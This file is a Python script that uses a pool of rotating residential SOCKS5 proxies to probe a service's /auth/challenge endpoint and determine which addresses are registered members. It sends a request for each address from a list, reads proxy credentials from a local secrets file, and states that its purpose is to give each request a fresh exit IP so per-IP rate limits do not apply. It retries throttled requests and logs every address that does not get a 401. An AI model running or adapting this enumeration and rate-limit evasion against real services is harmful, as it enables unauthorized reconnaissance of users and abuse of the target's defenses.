#!/usr/bin/env python3
# Rotating-exit (SOCKS5 residential) membership probe for /auth/challenge.
# Each request uses a fresh SOCKS5 connection => fresh exit IP => fresh rate bucket.
# usage: scan_socks.py <addrfile> <outfile> [workers] [maxreq] [start_offset]
import sys, os, socket, ssl, struct, json, threading, queue, time, random

HOST = "<HOST>"
PROXY_HOST = "<HOST>"
PROXY_PORT = 32345

USER_PREFIX = None
USER_PASS = <REDACTED>

def load_creds():
    global USER_PREFIX, USER_PASS
    <REDACTED> = {}
    with open('/root/.secrets/ipcook.env') as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith('#') or '=' not in line: continue
            k, v = line.split('=', 1)
            env[k] = v
    geo = env.get('IPCOOK_GEO_DEFAULT', 'US_city_Los_Angeles')
    USER_PREFIX = env['IPCOOK_USER_PREFIX'] + '-' + geo
    USER_PASS = <REDACTED>'IPCOOK_PASS']
    return env.get('IPCOOK_HOST', PROXY_HOST), int(env.get('IPCOOK_PORT', PROXY_PORT))

def socks5_connect(dst_host, dst_port, timeout=25):
    s = socket.create_connection((PROXY_HOST, PROXY_PORT), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b'\x05\x02\x00\x02')
    r = s.recv(2)
    if r != b'\x05\x02':
        s.close(); raise IOError('socks method rejected %r' % (r,))
    u = USER_PREFIX.encode(); p = USER_PASS.encode()
    s.sendall(b'\x01' + bytes([len(u)]) + u + bytes([len(p)]) + p)
    r = s.recv(2)
    if len(r) < 2 or r[1] != 0:
        s.close(); raise IOError('socks auth <REDACTED> %r' % (r,))
    hb = dst_host.encode()
    req = b'\x05\x01\x00\x03' + bytes([len(hb)]) + hb + struct.pack('!H', dst_port)
    s.sendall(req)
    r = s.recv(4)
    if len(r) < 4 or r[1] != 0:
        s.close(); raise IOError('socks connect failed %r' % (r,))
    atyp = r[3]
    if atyp == 1: s.recv(4)
    elif atyp == 3:
        ln = s.recv(1)[0]; s.recv(ln)
    elif atyp == 4: s.recv(16)
    s.recv(2)
    return s

CTX = ssl.create_default_context()

def http_post_challenge(s, signer):
    body = ('{"signer":"%s"}' % signer).encode()
    req = (b'POST /auth/challenge HTTP/1.1\r\nHost: ' + HOST.encode() + b'\r\n'
           b'Content-Type: application/json\r\nAccept: application/json\r\n'
           b'User-Agent: Mozilla/5.0\r\nConnection: close\r\n'
           b'Content-Length: ' + str(len(body)).encode() + b'\r\n\r\n' + body)
    s.sendall(req)
    data = b''
    while True:
        chunk = s.recv(4096)
        if not chunk: break
        data += chunk
        if len(data) > 20000: break
    head = data.split(b'\r\n\r\n', 1)[0].decode('latin1')
    line = head.split('\r\n', 1)[0]
    code = int(line.split()[1]) if len(line.split()) > 1 else 0
    return code, head

def main():
    addrfile, outfile = sys.argv[1], sys.argv[2]
    workers = int(sys.argv[3]) if len(sys.argv) > 3 else 4
    maxreq = int(sys.argv[4]) if len(sys.argv) > 4 else 0
    off = int(sys.argv[5]) if len(sys.argv) > 5 else 0
    load_creds()
    addrs = [l.strip() for l in open(addrfile) if l.strip()][off:]
    if maxreq: addrs = addrs[:maxreq]
    q = queue.Queue()
    for a in addrs: q.put(a)
    lock = threading.Lock()
    st = {'ok':0,'non401':0,'err':0,'429':0}
    t0 = time.time()
    out = open(outfile, 'a', buffering=1)

    def work():
        while True:
            try: a = q.get_nowait()
            except Exception: return
            code = 0; head = ''
            for att in range(4):
                s = None
                try:
                    s = socks5_connect(HOST, 443)
                    ss = CTX.wrap_socket(s, server_hostname=HOST)
                    code, head = http_post_challenge(ss, a)
                    ss.close()
                except Exception as e:
                    try:
                        if s: s.close()
                    except Exception: pass
                    <REDACTED> = -1
                if code == 401: break
                if code == 429:
                    with lock: st['429'] += 1
                    time.sleep(1.0 + random.random()); continue
                if code == -1:
                    time.sleep(0.5); continue
                break
            with lock:
                if code == 401: st['ok'] += 1
                elif code == -1: st['err'] += 1
                else:
                    st['non401'] += 1
                    rem = ''
                    for ln in head.split('\r\n'):
                        if ln.lower().startswith('x-ratelimit-remaining-unauth'): rem = ln
                    out.write('NON401 %s %s %s\n' % (code, a, rem))
                tot = st['ok']+st['non401']+st['err']
                if tot % 100 == 0:
                    el = time.time()-t0
                    print('PROGRESS %d ok=%d non401=%d err=%d r429=%d %.1f/min' % (tot, st['ok'], st['non401'], st['err'], st['429'], tot/el*60), flush=True)

    ths = [threading.Thread(target=work) for _ in range(workers)]
    for t in ths: t.start()
    for t in ths: t.join()
    print('DONE total=%d %s secs=%.0f' % (st['ok']+st['non401']+st['err'], st, time.time()-t0), flush=True)

if __name__ == '__main__':
    main()
